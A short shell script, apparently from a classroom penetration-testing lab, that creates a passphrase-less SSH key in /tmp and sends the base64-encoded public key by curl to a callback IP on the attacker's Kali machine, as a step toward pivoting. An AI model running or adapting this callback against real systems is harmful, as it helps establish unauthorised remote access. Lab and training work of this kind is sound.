#!/bin/sh
set -eu

if [ "$#" -ne 1 ]; then
  printf 'Uso: %s <IP_DA_KALI_NA_VPN_DA_SALA>\n' "$0" >&2
  exit 2
fi

callback_ip=$1
key=/tmp/capstone-vpn-pivot

if [ ! -f "$key" ]; then
  ssh-keygen -q -t ed25519 -N '' -f "$key"
fi

public_key=$(base64 -w0 "$key.pub")
curl -sS --max-time 5 "http://$callback_ip:8088/key/$public_key" >/dev/null || true
